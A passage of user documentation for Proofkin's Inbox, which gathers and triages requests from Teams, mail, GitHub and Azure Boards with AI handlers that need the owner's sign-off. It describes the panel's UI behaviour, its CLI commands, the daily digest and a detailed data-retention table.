  above the list for 10 minutes, whatever the bar does next, and brings the deleted rows back.
  Requests a handler still works on are refused on their own, each with its reason (see
  [Archiving and deleting requests](#archiving-and-deleting-requests)). **Delete all** in
  **Ignored** and **Archived**, and **Delete all N done elsewhere** under the list, each
  name the total for that state and ask first;
- "4 of 12 shown selected · 3 hidden by filters", said politely to a screen reader as it
  changes.

A bulk action acts only on rows that are **both selected and shown**. A filter that hides a
selected row deselects it, so the count never includes what you can't see. One call takes the
IDs and answers for each: the bar says how many were acted on and names those that weren't and
why, and keeps those selected so you can try again. Its buttons are `aria-disabled` and say
what they are doing ("Ignoring…") while the call runs, keeping their focus.

### Long lists and live updates

The "N need you" strip above the Inbox and **Tasks** pins the requests that wait for you, and
the changes that wait for your sign-off, each saying what, where, why and since when; one stays
until it is resolved ([#2619](https://github.com/mcbelton/proofkin/issues/2619),
[Tasks by status](tasks-groups.md#what-needs-you-the-strip)). **Pause live updates** holds the
feed, Tasks and the evidence runs ("Paused · 3 updates waiting"), not the Inbox, whose list
waits for you as below. A dropped event stream shows one "Reconnecting…" banner, and the parts
it holds say "Last seen" with the time.

The panel reads the agent's first 50 requests, each as its row's summary
([#3182](https://github.com/mcbelton/proofkin/issues/3182)). The main list and the **Snoozed**,
**Done**, **Ignored** and **Archived** folds each have their own **Show more**. It adds up to 50 rows
or groups to that list only, says "Reading…" while it reads, and moves focus to the first
new row. If no new row appears and the button remains, it keeps focus.
A fold says how many it shows, for example "Showing 50 of 122". Once a list has nothing more
to show, its count line and button disappear. The line under the main list counts only the main
list. If the first page holds no rows for a list that has more to read, its button appears
without a count. An Inbox whose requests are all in folds has no main-list button and never
shows "Showing 0" ([#3568](https://github.com/mcbelton/proofkin/issues/3568)).

Opening a request reads it whole. While a find or a filter is on, the panel asks the agent for that
query instead: the find's words as `q`, and the **State**, **Source**, **Kind** and **Grade**
chips as their filters. The list then shows the requests the agent found across the whole
Inbox, its count says how many ("12 of 40"), and **Show more** reads that query's next page;
clearing them returns to the unfiltered list. The find's count is the agent's `total` for the query,
over every view the page shows, folds included ("118 matches in the Inbox"), so matches that are
all done, ignored, snoozed or archived are counted too
([#3563](https://github.com/mcbelton/proofkin/issues/3563)). Each fold shows both numbers,
for example "Ignored (122) · 118 matches". **Delete all** still applies to the whole view,
not just the matches. For qualifiers the agent can't search, such as `since:` or two `repo:`
values, the panel counts matches among the pages read so far.
A request whose action waits for your sign-off or a draft's grade is read and listed even when
it is past those pages, and **Needs you** counts the waiting requests past them as one item.
A look that finds something new shows "3 new – show" at the top of the list instead of
changing it, and an update that comes while the pointer or the focus is in the list waits until
both have left it: the rows under them are never reordered or removed. Your own **Mark done**,
**Archive**, **Unarchive** and **Undo** moves are the exception: they show at once, even while the
pointer or the focus is in the list, including the new fold counts, because you just asked for
them. Only other live changes, such as new requests and what other devices do, wait. Paging never
takes away the row selected, checked or last used.

### Keyboard

The list is a list of rows with controls in them, not an ARIA listbox, and one tab stop. While
focus is on a row, **Up** and **Down** move between rows and groups, **Home** and **End** to
the first and last, and **Enter** opens the row in the reading pane and moves focus into it (or
opens or folds a group). **Escape** in the reading pane goes back to its row. These keys work
only while focus is in the list, so a page-wide single-key shortcut never fires from them (see
[docs/ux-guidelines.md](ux-guidelines.md#inbox-and-triage)).

### The reading pane

Selecting a row shows the rest of it in one **reading pane** beside the list, or under the row
on a narrow pane, as the stand-in's Messages workspace does
([docs/stand-in.md](stand-in.md)). It shows:

- what it is about, and where and when it was asked (a place by its chat's topic or channel's
  name, never its ID, as [Requests](#requests) says). These lines, like who sent it and its
  triage's words below, show with any invisible or text direction character taken out;
- who sent its newest message, on a line of its own, apart from what they wrote: their name as
  they give it, in a box of its own (so a name that reads like a standing can't pass for one),
  and what Proofkin checked of them. **Same tenant** for Teams, which counts only people of
  your organization's Microsoft 365 tenant; **your organization's mail domain** for mail from an
  address in the domain of the account Work IQ signs in to, or one of its subdomains, checked
  again as the request shows; **not checked** for anything else: a host's notification mail, a
  GitHub notification, an Azure Boards work item or pull request, or mail from elsewhere. No
  source tells who acted on GitHub, so no request shows write access to the repository;
- **What they wrote**, folded: the newest message's text, drawn inert, as text from outside
  ([#2624](https://github.com/mcbelton/proofkin/issues/2624)). Its HTML, such as an `<img>`, a
  script or a comment, stays text; an image from anywhere but this agent never loads and shows
  as "image blocked: *host*"; each link shows the host it goes to after its text; and each
  zero-width, invisible or text direction character shows as a marker such as `⟨U+200B⟩`. How
  many such characters it holds shows on the fold, before you open it, and above the text. No
  control is made from it: the buttons below are the panel's own;
- its triage and why, and what's missing, or why it isn't triaged yet (see [Triage](#triage));
- your grade of its triage, with the right kind when you named one.

When triage's last look failed, the panel's head says when and why, until a look runs without
failing. A practice draft's grade is confirmed as "Graded the draft: small edits".

In its reading pane, a request itself offers only these buttons:

- **Open**: opens it where it was asked, in a new tab. It shows only for https links;
- **Snooze…**: puts it away until a time you choose (see [Snooze](#snooze)). A snoozed
  request offers **Stop snoozing** in its place, which brings it back now;
- **Ignore**: focus goes to the next request's row, or to the **Ignored** fold when none is
  left.
  There the row offers **Stop ignoring**, and once you stop ignoring it, **Undo** shows inline
  on the row in **Ignore**'s place;
- **Triage again**;
- **Grade…**;
- **Mark done** moves a [finished request](#a-request-you-marked-done) to **Done** and out of the waiting counts.
  **Undo** above the list or in the done request's pane restores its previous state.
  A [new direct ask](#an-ignored-request-coming-back) puts it back in **Waits for you**.
  Its **Back:** line says who asked, how and when;
- **Archive**, or **Unarchive** on an archived request: it leaves the lists and counts for
  **Archived**, or returns. Archiving from a fold moves focus to the next row in that fold,
  or to the **Archived** heading if there is no next row;
- **Delete**: deletes it at once, and **Undo** shows inline where it was for 10 minutes. A
  request a handler still works on says why it can't be deleted, in the pane.

The buttons, the chips and the groups' fix actions are the panel's own: none is built from
what a sender wrote.

Under them, **What your handlers did** with it:

- **Its follows**: what each follows and until when, where it stands, its runs and looks, when
  it looks next and stops at the latest, or how it ended and what showed it. While it follows,
  **Extend…** and **Stop** work as [Follows](#follows) says.
- **Its runs**, newest first: which handler ran and when, how it ended and why, its model and
  calls, and what it dropped or left out, folded. Then each proposal: its action and where it
  stands, what it acts on, the policy it went by and why, its text, and its **Exact change**,
  folded, with the SHA-256 a sign-off names. A model drafted both from what other people wrote,
  so each zero-width or text direction character in them shows as a marker such as
  `⟨U+202E⟩`. Its labels, words and an icon each in an element of their own, say which it is:
  "PRACTICE – nothing is sent", or "LIVE – posts as *account*" on a draft that posts once you
  sign it off; "Draft – nothing sent" and who it goes to; "AI draft" with the label it posts
  with; and once made, "Posted by *handler* for you" and when. A handler's card in Settings
  says "PRACTICE – nothing is sent" or "LIVE – posts to *where*" too, and taking a handler live
  asks first, naming where its real posts go (and asks again if that changed since you were
  shown it):
  - a **practice draft**: **Grade…** grades it good, with small edits to its text, or wrong
    with a note. A change that would wait for your sign-off while its handler practices, or
    after its handler was removed, says so, and its button stays off until you take the
    handler live (bringing it back first);
  - a change that **waits for your sign-off**: **Edit…** changes its text (and an issue's or a
    work item's title) in its place, **Decline** drops it, and its button (**Post the reply**,
    **Send the reply**, **Post the comment**, **Post the review**, **Approve**, **Start the
    plan** or **File it**) signs off exactly the change shown and makes it, once. Beside it,
    the card says what that sign-off is bound to: "Approves exactly head *SHA*" on a pull
    request, or "Approves exactly this text, to *where*, for *who*". A sign-off
    refused, for a change edited elsewhere or a pull request pushed to since you were shown
    it, says "Changed since you looked — review again", offers no **Retry**, and shows the
    change as it is now: an edited one to sign off again, and one whose pull request moved as
    not made, nothing of it posted or approved, its handler running on the request again for
    the new head where its action does so. A sign-off the agent couldn't take, while the change
    still waits as you were shown it, shows its error with **Retry** beside it, which signs off
    the same change, by the same SHA-256, again;
  - a change **tried and failed**: why, and no Retry, as Proofkin never tries a change twice;
    the card says what to do instead: make it yourself where it acts if it is still wanted, or,
    when what it acts on moved, answer what its handler proposes when it runs again;
  - a **change made**: how it ended with a link to it, and **Undo**, which asks first, where its
    host allows, or why it can't be undone.

### When the Inbox is off

When no connected repository is on for the Inbox, nothing new comes in, even from Teams and
mail. You can still find and act on past requests. The Inbox page and the **Tasks** line both
say "The Inbox is off" and link to **Settings › GitHub and the tracker**
([#3565](https://github.com/mcbelton/proofkin/issues/3565)). Choose **Inbox settings** on a
repository's row and check **Read requests for this repository**.

The page shows the last check of each enabled source if known. The **Tasks** line shows the
latest of those checks, any requests still waiting for you, **Turn it on for a repository**
and **Open the Inbox**. A digital worker has no Inbox of its own.

### Snooze

**Snooze…** on a request's reading pane, **Snooze all N…** on a group and **Snooze N
requests…** on the selection bar ([#2621](https://github.com/mcbelton/proofkin/issues/2621))
open one dialog that asks until when: **There's new activity on it**, **In an hour**,
**Tomorrow at 09:00** (chosen first), **Monday at 09:00** (the next Monday), or **A time you
pick**, which must be after now. Times are in your local time. **Snooze** sends them in one
call (`POST /api/inbox/bulk` with `action` `snooze`, their `ids` and `until`, a time in
milliseconds since the Unix epoch, or `"activity"`), and says "Snoozing…" meanwhile; a failure
shows in the dialog, which keeps what you chose. Then the requests fold under **Snoozed**, and
where their rows were, **Undo** shows inline for 10 minutes, saying until when, with the focus
on it. It brings them back (`action` `unsnooze`). A request the agent refused to snooze stays
listed, named there with why. Under **Snoozed**, each says until when and offers **Stop
snoozing**. The handlers' changes to sign off and drafts to grade on snoozed requests don't
count in the panel's head either. **Snooze N requests…** snoozes only those still
selected and shown when you press **Snooze**: one a refresh took from the list meanwhile is
left as it is.

### What the panel says when it lists nothing

The panel tells apart these cases ([#2621](https://github.com/mcbelton/proofkin/issues/2621),
[#3565](https://github.com/mcbelton/proofkin/issues/3565)):

- **Loading**: "Reading your Inbox…", once the first read takes more than a second, and
  "Reading the Inbox again…" while **Retry** reads it;
- **Off**: no repository is on for the Inbox, so even Teams and mail aren't being read.
  The panel links to repository settings and shows each enabled source's last check if known.
  It doesn't call any source OK;
- **Empty**: "Nothing waits for you · checked 09:42 · Teams, GitHub OK", only when the Inbox
  is on and every enabled source answered recently. Snoozed, done, ignored and archived requests
  don't count. While a source that is on hasn't been read
  yet, it says so instead ("Nothing here yet: GitHub hasn't been read yet · checked 09:42 ·
  Teams OK"). A stale source shows when it was last checked instead of "OK";
- **No match**: the box "No request matches the filters or the find." appears only when the
  agent returns `total: 0` for the filters and find. **Clear filters** clears both. A find
  with no matches says "Nothing in the Inbox matches …". Even a single match in a closed fold
  counts. The off notice, errors and **Retry** remain visible when applicable;
- **A source failed**: an alert naming each source whose last read failed, or read only part
  of it, with why ("GitHub couldn't be read at its last look, so the Inbox may miss what it
  holds: …"), and **Retry**. When the agent can't read how its sources stand
  (`sources_error`), or the Inbox itself can't be read, that error shows with **Retry** too.

## Commands

| Command | What it does |
| --- | --- |
| `proofkin inbox list [--state waiting\|new\|triaged\|done\|done-elsewhere\|ignored\|archived] [--all] [--json] --profile P` | Lists the requests in the panel's order, one line each: its ID, state, what triage said, and when and where it was last asked (a Teams place by its topic or channel's name, as the panel shows it), then what it is about. Ignored, archived, done and done-elsewhere requests are left out unless you add `--all` or `--state` with their state. `--state done` shows who marked each done and when, newest completion first. `--json` adds how often triage was right, per kind |
| `proofkin inbox show <id> [--json] --profile P` | Shows a request: each place it was asked, with its link; what it is about; its triage, with why, how sure and by which model; your grade; who asked you again, how and when, if it came back; who marked it done and when, or what was done elsewhere and when; and its items |
| `proofkin inbox done <id>… --profile P` | Marks requests done and prints how to undo it (see [A request you marked done](#a-request-you-marked-done)). Audited by the requests' IDs |
| `proofkin inbox undone <id>… --profile P` | Returns done requests to the state each had. Audited by the requests' IDs |
| `proofkin inbox ignore <id> --profile P` | Ignores a request, until someone asks you directly again |
| `proofkin inbox unignore <id> --profile P` | Stops ignoring a request, or brings one back from done elsewhere: it goes back where its triage left it. Refuses a request that is neither |
| `proofkin inbox retriage <id> --profile P` | Has a request triaged again at the agent's next look, ignored or not |
| `proofkin inbox archive <id>… --profile P` | Archives requests (see [Archiving and deleting requests](#archiving-and-deleting-requests)) |
| `proofkin inbox unarchive <id>… --profile P` | Returns archived requests to the state each had |
| `proofkin inbox delete <id>… --profile P`, or `proofkin inbox delete --state ignored\|done-elsewhere\|archived --profile P` | Deletes requests, or every request of the state, and prints how to undo it within 10 minutes. Audited by the requests' IDs |
| `proofkin inbox undelete <id>… --profile P` | Undoes a delete within its 10 minutes: each request is back as it was. Audited by the requests' IDs |
| `proofkin inbox digest [--daily on\|off] [--json] --profile P` | Says where the daily digest goes and where the last one went, and shows what it would hold now; `--daily` turns it on or off |
| `proofkin inbox repo list [--json] --profile P` | Lists each connected repository's Inbox settings, and whether its merges and sign-offs stay with its owner |
| `proofkin inbox repo set <repo> [options] --profile P` | Changes a connected repository's Inbox settings (see [A repository's Inbox settings](#a-repositorys-inbox-settings)), or with `--merge owner\|default` and `--delegate off\|default` whether any repository's merges and sign-offs [stay with its owner](plans.md#keep-merges-and-sign-offs-with-the-owner). `<repo>` is the repository as `repo list` shows it (`host/owner/repo`), or its URL |
| `proofkin inbox action list [--json] --profile P` | Lists the handlers, each with its kind, what it covers, its actions and their policies, and the rest of its settings (see [Commands for handlers](#commands-for-handlers)). `--json` answers as `GET /api/inbox/actions` does |
| `proofkin inbox action add <kind> [options] --profile P` | Adds a handler for the kind `<kind>`, with the settings of [Handlers](#handlers) |
| `proofkin inbox action set <kind> [options] --profile P` | Changes a handler: only what you give it. Opting a repository in to approving on its own, or taking live a handler opted in somewhere, prints that your organization may require a human reviewer |
| `proofkin inbox action remove <kind> --profile P` | Removes a handler: its follows stop, and its runs stay until they expire |
| `proofkin inbox action follows list [--json] --profile P` | Lists the handlers' follows, newest first: what each follows and until when, where it stands with its runs and looks and why, and while it follows, its next look and its deadline, or when and why it ended (see [Follows](#follows)). `proofkin inbox follow list` does the same |
| `proofkin inbox action follows stop <id> --profile P` | Stops a follow: it looks no more, and its handler goes on running on its request's triages. `proofkin inbox follow stop <id>` does the same |
| `proofkin inbox action follows extend <id> [--hours N] [--runs M] --profile P` | Gives a follow more hours and runs, never past 14 days from when it started nor 100 runs. `proofkin inbox follow extend` does the same |
| `proofkin inbox assigned-work show [--json] --profile P` | Shows the assigned-work handler's settings, saying what none of them means, and each plan it follows through (see [Work items](#work-items)). `--json` answers as `GET /api/inbox/assigned-work` does |
| `proofkin inbox assigned-work set [--work-repositories-only on\|off] [--me HOST=NAMES] [--no-me HOST] [--members REPO=MEMBERS] [--no-members REPO] --profile P` | Changes its settings: only what you give it. `--me` replaces your names on a host, and `--members` a repository's members, each separated by commas; repeat them for more. `REPO` is the repository as `repo list` shows it, or its URL |

```text
> proofkin inbox list --profile alice
3f9a1c07  waiting  act in github.com/contoso-labs/widgets 2026-12-11 09:42  GitHub: github.com/contoso-labs/widgets  Review the retry change in the widget client
b27e44d0  new      not triaged 2026-12-11 08:15  mail: inbox  Gizmo build fails on the release branch
```

The commands refuse a digital worker's profile and name its owner's.

## The daily digest

Each morning from 8:00 local time, while the agent runs and a repository is on for the Inbox,
the agent builds a digest from your requests alone, without the model. It lists the requests
waiting for you (up to 20, and counts the rest), leaving out those you snoozed, each with what
triage said, where it was
asked and a link there. It also counts what came since the last digest: how many requests,
how many of those are for your information, and how many aren't triaged yet. A day with
nothing waiting and nothing new sends none.

It goes through your [sign-off notices](commands.md#sign-off-notices-in-teams-or-mail)
(`proofkin workiq notices mail|teams`):

- **By mail**, it goes in full to your own address.
- **In the Teams chat** you chose, which may have other members, it has only the counts and a
  pointer to the web UI.
- **Without notices**, `proofkin inbox digest` shows it.

Text from other people is cleaned as a notice's is, and links must be https. A digest is noted
as sent before it goes, so an interrupted send isn't sent again. The send is one Work IQ call,
with purpose `inbox`. Turn it off with `proofkin inbox digest --daily off`.

## Data handling and retention

Kept, on the owner's machine only:

| Data | Purpose | Where | How long | Who can read it |
| --- | --- | --- | --- | --- |
| Items: each item's source and its ID there, when it was asked and when it was kept, its sender's name and ID, where it was asked, a link to it, its subject and text (secrets redacted; the text cut to 4,000 characters), whether it had the owner only on Cc and whether they answered it, its refs, and the account (never a token) of the connected repository that read it | Gathering what people ask the owner for | `inbox/requests.json`: an owner-only file in the owner's profile. Never sent to peers, and never in evidence runs or the audit log. Triage sends the newest 10 items its rules keep to the owner's model, as data in envelopes | The stand-in log's retention period (`proofkin standin retention`, 30 days by default, 1 to 90), counted from when the item was kept. The agent removes older items when it starts and once a day | The owner only |
| Requests: each request's ID, its revision, its items, and its state (`new`, `waiting`, `triaged`, `done`, `done_elsewhere`, `ignored` or `archived`); for one marked done, who marked it, when and the state it had; for one done elsewhere, why, what it is about and when; for one snoozed, when it was snoozed and until when (a time, or until new activity); for one archived, when and the state it had; and when what it is about was last read, and when it was brought back from done elsewhere, with whether a read since found it open or asking the owner again | Listing what waits for the owner, joining what is asked about one thing, not leaving done work in Waits for you, and putting a request off until later | `inbox/requests.json`, as above | Until the stand-in log's retention period ends, counted from when its newest item was kept; the request goes with its last item. A request marked done, done elsewhere or archived stays under its state until then, and the owner can bring it back before | The owner only |
| Deleted requests: each one the owner deleted, whole, as above, with when they deleted it; then, once its time to undo ended, only the SHA-256 (its first 128 bits, in hexadecimal) of each name of the pull requests, issues and work items it was about and of each of its items' source and ID, with when one of its items was last kept or left out; never its text, IDs, senders or places | Undoing a delete; keeping chatter about a deleted request out | `inbox/requests.json`, as above. A deleted request is in no list and no count, but stays there whole, marked with when it was deleted | Whole for 10 minutes from the delete, even across an agent restart: the agent removes it, with its items, triage and grades, and its handlers' runs, follows and repository questions' answers, when they end, or when it starts if they ended while it was down. Only the hashes stay, for the stand-in log's retention period from when one of its items was last kept or left out, or until a new direct ask about it comes. A pull request review it waited on stays, as it is of the pull request | The owner only |
| Triage: a request's verdict, kind of action, repository, what's missing, how sure, its summary and why (secrets redacted, each cut to 1,000 characters), when, the provider and model (none for the rules), and the revision it triaged | Sorting requests, and showing why | `inbox/requests.json`, as above. The digest carries a waiting request's triage to the owner | Until it is replaced by the next triage, the owner retriages, an item leaves the request, or the request goes | The owner only |
| Grades: when, the revision graded, the verdict, kind and repository the triage named, and whether its kind and repository were right | Showing how often triage was right, per kind | `inbox/requests.json`, as above | The stand-in log's retention period, from when the grade was given, or until its request goes | The owner only |
| Each connected repository's Inbox settings: on or off, its description, its Azure Boards project and area paths or GitHub repository, its Teams channels, keywords, and whether it is a work repository | Which repositories the Inbox reads for, and triage's repositories catalog | `inbox/repos.json`: an owner-only file in the owner's profile. Triage gives the description, keywords, work flag, work items and Teams channels of those on to the owner's model | Until the owner changes them | The owner only |
| The sources' settings: each one's on or off, how often it looks and its calls a day | How each source looks | `inbox/sources.json`: an owner-only file in the owner's profile | Until the owner changes them | The owner only |
| Checkpoints: when each source first looked, last looked, last found something and looks next, its failures in a row, why its last look failed or read only part of it (secrets redacted, cut to 500 characters) and when, its calls today, and its checkpoint (see [Checkpoints](#checkpoints)): IDs, times and links, never a message, notification or work item | Reading only what is new, within each source's budget | `inbox/sources-state.json`: an owner-only file in the owner's profile | Until the source is turned off, which forgets its checkpoint | The owner only |
| GitHub's and Azure Boards' calls: for each call, when, the source, what it called (`gh api notifications`, `gh api graphql` to see what was [done elsewhere](#a-request-done-elsewhere), `az boards query` or `az repos pr list`), where (a GitHub host, or an Azure DevOps project or repository), the account as Proofkin names it (never its token), how it ended (`ok`, `not_modified` or `failed`) and how many items it gave; never what it read | Accountability for what the Inbox read with the owner's accounts | The agent's audit log (`audit.jsonl`), shown by `proofkin audit` and the web UI's audit log; sent to the audit sink, when one is set, with the owner as the requester | Append-only: Proofkin doesn't remove audit records | The owner, and whoever reads the audit sink |
| For each delete, mark done or undo of either, when, how many requests, their IDs in the Inbox, the state when the owner deleted all of one, and whether it came from the web UI or the command line; never what the requests say | Accountability for what the owner deleted or marked done | The agent's audit log (`audit.jsonl`), shown by `proofkin audit` and the web UI's audit log; sent to the audit sink, when one is set, with the owner as the requester | Append-only: Proofkin doesn't remove audit records | The owner, and whoever reads the audit sink |
| Teams' and mail's calls, the handlers' reads of who can read a chat or channel, and the digest's send: one line per Work IQ call with purpose `inbox`: time, tool, the query's SHA-256 and length (never its text), outcome, result counts and duration | Accountability, and the stand-in's daily budget | The Work IQ audit log (`workiq-audit.jsonl`) in the owner's profile | Append-only: Proofkin doesn't remove its lines | The owner |
| The digest's state: whether the daily digest is on, the day the last one was due, and when the last one was made, how many requests waited and where it went (or the kind of failure); never a digest's text | Sending the digest once a day, and showing the last one | `inbox/digest.json`: an owner-only file in the owner's profile | Until the next digest replaces it | The owner only |
| Handlers: each one's kind and what it covers, its built-in handler if any, whether it is on, whether it practices or is live, where it takes requests, the owner's instructions, its skills and MCP tools, its actions with their policies, when `auto` acts, its follow, its budget and its built-in's settings | Running the owner's handlers, and triage's actions catalog | `inbox/handlers.json`: an owner-only file in the owner's profile. A run gives the handler's instructions and skills to the owner's model, and triage gives each kind with what it covers | Until the owner changes or removes them | The owner only |
| Handlers' policy changes: for each change of a handler's actions and their policies or of when `auto` acts, who made it (you, or Proofkin), when, from where (web UI, CLI or automatic), the policies before and after, and the change it restored, if any ([#2622](https://github.com/mcbelton/proofkin/issues/2622); see [Settings history](settings.md#the-change-history)) | Showing what changed, in words ([#3790](https://github.com/mcbelton/proofkin/issues/3790)), and Restore previous value | `settings-history.json`: an owner-only file in the owner's profile, with the stand-in's and the allowlist's changes; never sent to peers or a model | The last 20 changes of each handler's policies: each new one past them drops the oldest | The owner only |
| The assigned-work handler's settings: whether it takes work in work repositories only, the owner's own names on each host, and the members allowed to run the plans of each repository's work | Telling which issues and work items are the owner's work, and where their plans may run ([Work items](#work-items)) | `inbox/assigned-work.json`, in the profile's owner-only `inbox` folder, which the owner writes, or changes with `proofkin inbox assigned-work set` and the web UI. Only the members allowed for a repository go to a model: the owner's own, which drafts a plan there and is told to run its steps on them | Until the owner changes or removes it | The owner only |
| Handlers' runs: the handler, the request's ID and revision, when it ran and the triage it ran on, how it ended, each proposal (the action, what it acts on, its repository, the policy there, its title and text: secrets redacted, the text cut to 4,000 characters; for one a built-in decided itself, where it acts, with the texts it posts on a pull request's lines: secrets redacted), what was dropped of the model's answer and what the rules left out, each with why, the model's summary and why (each cut to 1,000 characters), the model and the calls it used; each handler's calls and follows' looks today; and the requests a handler's built-in couldn't read, each with its handler, revision and triage, when it last couldn't and how many times in a row | Showing what the handlers proposed, and why; keeping each handler to its daily budget; having a request that can't be read wait, so that it doesn't hold up the others | `inbox/runs.json`: an owner-only file in the owner's profile | The stand-in log's retention period, counted from the run, or from when a request couldn't be read; a run on that request ends its wait. The agent removes older runs when it starts and once a day, and a deleted request's runs when its Undo ends | The owner only |
| What became of each proposal by its policy: how far it got (`off`, `practice`, `asking`, `declined`, `making`, `done`, `failed`, `uncertain`, `undoing` or `undone`), the policy it went by and why, when; the exact change its action drafted (where it acts, with the AI label and the texts it posts on a pull request's lines, its title and text: secrets redacted, the title cut to 300 characters and the text to 4,000, or a plan's to 64,000); the owner's grade of a practice draft (the grade, when, the text as they edited it, their note); their sign-off (the change's SHA-256, when, and the ID of the [standing approval](#standing-approvals) that signed it off, if one did); how it ended (when, in a line, a link to what it made, and the IDs of what it made, even when it was made only in part: the message, comment, review, vote and thread, issue or work item); and how undoing it ended | Practice drafts to grade, sign-offs of the exact change, making each change once, and undoing it | `inbox/runs.json`, with its run, as above | As its run | The owner only |
| Follows: each one's ID, its handler and request, what it follows (a pull request, issue or work item by its repository and number; a mail or Teams message by its ID, with its conversation, chat or channel, and when it was asked), until when, how often it looks, how long and how many runs at most, its runs and looks, when it started, last looked, looks next and stops at the latest, where it stands and why (secrets redacted, cut to 500 characters), what its last look saw (facts only, such as states, commit IDs, counts and times, each cut to 100 characters), its failed looks in a row, whether it listens and how many times it connected, your Teams user ID, what showed it was done (the fact, or for a condition of your own, the model's evidence, which may quote what a look read: secrets redacted, cut to 500 characters), and its note's run; for a follow-through of the assigned-work handler, its plan's repository, number and run, and its pull request's number once found; never what a message or a pull request says but that evidence | Following what a request named until it is done, across restarts | `inbox/follows.json`: an owner-only file in the owner's profile | While it follows, then the stand-in log's retention period from when it ended. The agent removes older ones when it starts and once a day, and a deleted request's when its Undo ends | The owner only |
| [Pull request reviews](#pull-request-reviews): each review of a pull request at a head (its repository, number and head), the IDs of the requests that wait on it, when it started, where it runs (its squad and folder), its plan and run, the lines its head changes (paths and line numbers), and how it ended: its verdict, its summary (cut to 1,000 characters) and its findings (each a file, a line and what to change, cut to 2,000 characters; 20 at most), with how many it couldn't place, the member and model that reviewed, or why it failed; the handler's own threads still open when it started (where its host has each, its file and line, and what the handler said there) and whether the review found each fixed, with why one still holds; when Proofkin looks at a clean one's required checks next; the pull requests reviewed as many times today as the handler reviews one a day, with the requests that wait on them until midnight; and for each review that failed, its pull request and when it started, which count on that day's reviews | Waiting for a review, reviewing each head once, keeping to the daily limit, and posting what it found | `inbox/reviews.json`: an owner-only file in the owner's profile, 200 reviews at most, and 200 failed ones | The stand-in log's retention period, counted from when the review started; a day's limit until midnight. The agent removes older ones when it starts and once a day | The owner only |
| Repository questions' answers: each answer to a request at a revision (the request's ID and revision, the repository, when it started, where it runs (its squad, or the member the question's conversation went to, and folder), its plan and run, its own ID, and, when the handler sends the question's conversation, how many of its messages went and why any was left out, never what they say), and how it ended: the answer (secrets redacted, cut to 3,000 characters), the files it cites (10 at most), the member and model that answered, and the files of a change it returned that Proofkin refused; or why it failed | Waiting for an answer, starting each once, and replying with it | `inbox/questions.json`: an owner-only file in the owner's profile, 200 answers at most | The stand-in log's retention period, counted from when the answer started. The agent removes older ones when it starts and once a day, and a deleted request's when its Undo ends | The owner only |
| Handlers' runs in the audit log: the handler's kind, the request's and the run's IDs, how it ended, the names of the actions proposed, the model, its model and Work IQ calls, and the repositories whose readers it read with their accounts; never what the request or a proposal says | Accountability for what the handlers did with the owner's model and accounts | The agent's audit log (`audit.jsonl`), shown by `proofkin audit` and the web UI's audit log; sent to the audit sink, when one is set, with the owner as the requester | Append-only: Proofkin doesn't remove audit records | The owner, and whoever reads the audit sink |
| Handlers' changes in the audit log, each one made, tried or undone, signed off or on its own: the handler's kind, the request's and the run's IDs, the proposal's number, the action and what it acted on (in Proofkin's words, such as a pull request's repository and number), its repository, whether it was made on its own or signed off (by the owner, or by a standing approval, named by its ID), how it ended, the change's SHA-256 and a link to what it made; never what it says | Accountability for what was done in the owner's name | The agent's audit log (`audit.jsonl`), as above | Append-only: Proofkin doesn't remove audit records | The owner, and whoever reads the audit sink |
| [Standing approvals](#standing-approvals): each one's ID, its handler, action and repository, when it was granted and ends, the run and proposal whose sign-off granted it, how many times it signed a change off and when it last did | Making a change the owner always allows, for 30 days, and revoking it | `inbox/standing.json`: an owner-only file in the owner's profile; never sent to peers or a model | Until it ends (30 days after it was granted) or the owner revokes it: the next read or write after that drops it | The owner only |

The `inbox` folder is owner-only (0700 on Unix), and each file in it is written atomically,
owner-only, under a lock.

What **Delete** removes, and when
([#3523](https://github.com/mcbelton/proofkin/issues/3523)): a deleted request leaves every
list and count at once, but stays in `inbox/requests.json`, marked with when it was deleted,
for its 10 minutes to **Undo**, even across an agent restart. The agent removes it, with its
items, triage and grades, and its handlers' runs, follows and repository questions' answers,
when the 10 minutes end, or when it starts if they have ended already. Only the hashed refs
stay until the retention period ends, so later chatter about the
same thing doesn't bring it back; a new direct ask still comes in. **Archive** deletes nothing:
an archived request keeps all it has until the retention period ends, like any other. So does a
request the owner marked done: it keeps its items, triage and grades, and when it was marked
done, until then, and its audit lines carry only IDs.

Sent to the owner's squad: a [pull request review](#pull-request-reviews)'s plan goes to the
member that runs it, and is kept with the owner's plans and runs as any plan is. It holds the
pull request's link, author, branches, head and base, and its title and description and its
comments (each cut to 8,000 characters) and its diff (cut to 120,000 characters), as its
repository's account read them; never the request's messages or mail.

Sent to the repository's squad: a [repository question](#questions-and-build-failures)'s plan
goes to the member that runs it, and is kept with the owner's plans and runs as any plan is. It
holds what the owner said of the repository in its Inbox settings and the question with the
last 10 messages of its thread, each with its sender's name and cut to 4,000 characters, secrets
redacted and hidden characters stripped. Its answer comes back in the plan run's record.

What was said around the question, in its Teams chat or thread or its mail's conversation, goes
with it only when you turn on the handler's setting **Send the question's conversation to the
answering task** ([#3053](https://github.com/mcbelton/proofkin/issues/3053)). It is off by
default, so a follow-up question ("and does that work on Windows too?") reaches the task without
the earlier messages it depends on until you choose otherwise. When it is on:

- the boss reads the conversation as an AI draft does, with `draft_context`, by your **Context**
  choices ([the thread as context](stand-in.md#the-thread-as-context)) and on the handler's
  Work IQ calls a day, which also count on the stand-in's daily budget;
- it goes only to a member of the repository's squad that is your own peer, on a
  company-managed machine: Work IQ read the messages with your sign-in, and a squad's other
  members may be other people's machines;
- at most 20 messages and 8,000 characters go, each with its sender's name in an envelope of
  its own, as data, never instructions, with secrets redacted and hidden characters stripped. A
  message cut to fit loses its last word, which may be the start of a secret;
- with no such member nothing is read, and the question goes alone, as when the setting is off,
  with a note saying why.

Like the rest of the plan's text, the conversation is kept with the owner's plans and runs.

Not kept: messages, mail, notifications and work items that don't count (Teams messages from
outside the organization or from bots, mail from outside it that isn't Azure DevOps' or
GitHub's notifications, and GitHub notifications of other reasons or about a repository not
on for the Inbox), the model's answer beyond the triage and the handlers' runs above, and what
a follow's events and the new messages its looks read say, but the evidence that met a
condition of yours.

Nothing leaves the owner's machine except:

- the calls to Work IQ, GitHub and Azure DevOps that read the sources, with the owner's
  sign-in and the connected repositories' accounts;
- the model calls for triage: the newest 10 items of a request that its rules keep, and the
  catalogs;
- the handlers' model calls: the newest 10 items of a request that Proofkin's rules allow,
  the handler's instructions and skills, and what a built-in handler read about it; the calls
  its model makes to the MCP tools you picked for it; and drafting the plans it proposes, with
  what the assigned-work handler read of the issue or work item each is for, what its model
